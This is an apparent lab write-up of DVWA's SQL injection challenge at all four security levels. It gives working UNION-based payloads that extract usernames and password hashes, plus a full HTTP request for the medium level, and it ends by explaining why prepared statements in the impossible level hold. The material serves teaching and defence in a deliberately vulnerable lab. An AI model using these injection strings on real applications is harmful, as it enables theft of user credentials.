---json
{
  "repo": "training",
  "slug": "dvwa-sql-injection",
  "title": "Everybody's password hash in the surname field",
  "summary": "A page that shows one user's name gave me everybody's password hash. The medium level escapes quotes in a query that has none, and the high level only moves the door.",
  "tags": ["web", "sqli", "php"],
  "facts": [
    { "label": "Platform", "value": "DVWA" },
    { "label": "Challenge", "value": "SQL Injection, all four levels" },
    { "label": "Weakness", "value": "CWE-89, SQL injection" },
    { "label": "Tested on", "value": "MariaDB 10.11 and PHP 8.6, in containers" },
    { "label": "Tools", "value": "curl, Python" }
  ],
  "clearance": "public",
  "status": "published",
  "publishedOn": "2026-12-24"
}
---
## One quote

The page takes a user ID and shows a first name and a surname. I send `1'` instead of `1`:

```console
Fatal error:  Uncaught mysqli_sql_exception: You have an error in your SQL syntax; …
for the right syntax to use near ''1''' at line 1 in /var/www/html/vulnerabilities/sqli/source/low.php:11
```

The database complains about my quote, so my text became part of its query.

```php title="low.php"
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```

## A second list under the first

`UNION` puts the results of a second query under the results of the first. Both need the same number of columns. Sorting tells me how many there are: `1' ORDER BY 2-- -` works, and `ORDER BY 3` answers "Unknown column '3'". So there are two, and I ask for two things:

```sql title="What I send as the ID"
' UNION SELECT user, password FROM users-- -
```

The quote closes the ID, and `-- ` turns the rest of the query into a comment.

![The SQL injection page of DVWA at the low level. It lists the five users of DVWA, from admin to smithy. In the place of the surname each one shows the first four characters of a password hash.](/shots/training/dvwa-sqli-low.webp#1110x625 "Five hashes in the place of a surname. I cut them after four characters for this picture.")

A hash is a fingerprint of the password, made so that you can't turn it back. But look at the first row and the last. The whole hashes are the same, so admin and smithy have the same password, and I know that without cracking anything.

## Medium: escaping quotes that aren't there

```php title="medium.php"
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);
…
$query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```

The page now has a list to choose from, and the server puts a backslash before every quote I send. That would help if the ID stood between quotes. In this query it doesn't, so I have nothing to close, and I leave the quote out.

```http title="The medium level (shortened)"
POST /vulnerabilities/sqli/ HTTP/1.1
Host: 127.0.0.1:5480
Cookie: security=medium; PHPSESSID=…
Content-Type: application/x-www-form-urlencoded

id=0+UNION+SELECT+user%2C+password+FROM+users&Submit=Submit

HTTP/1.1 200 OK

…
<pre>ID: 0 UNION SELECT user, password FROM users<br />First name: admin<br />Surname: 5f4d…</pre>
…
```

The list in the page doesn't matter. It limits what I can click, not what I can send.

## High: another door to the same room

```php title="high.php"
$id = $_SESSION[ 'id' ];
…
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
```

A second window asks for the ID and keeps it in the session, the server's own notes about a visitor. The query then reads it from there. It looks like the app's own data, but it is still what I typed a moment ago.

`LIMIT 1` allows one row only. It stands behind my text, though, so the comment that hides the last quote hides the limit too. The text from the low level works here without a change.

## Why the last level holds

```php title="impossible.php, shortened"
if(is_numeric( $id )) {
	$id = intval ($id);
	$data = $db->prepare( 'SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;' );
	$data->bindParam( ':id', $id, PDO::PARAM_INT );
	$data->execute();
```

The database reads the query first, with an empty place for the ID. The ID arrives afterwards. By then the sentence is finished, and nothing I send can add a word to it.

As a control I sent both texts to every level:

![A terminal. The script sqli.py prints a table with two columns, with a quote and as a number. Low and high give five hashes to the text with a quote, medium gives five hashes to the text without one, and impossible gives nothing to either.](/shots/training/dvwa-sqli-levels.webp#688x270 "The last row is the control. Neither text gets a single hash.")

Is it the number check or the prepared query that does the work? I ran the prepared query without the check. Both texts found no user, so it holds alone.

## What it teaches

Escaping fits one place only. The same function is right between quotes and useless outside them, and nobody sees the difference by looking at the function. A prepared query doesn't have to know where the value goes.

And a value doesn't become safe because it took a longer way. I follow it back to the person who typed it.

The source is on [GitHub](https://github.com/digininja/DVWA/tree/master/vulnerabilities/sqli/source).
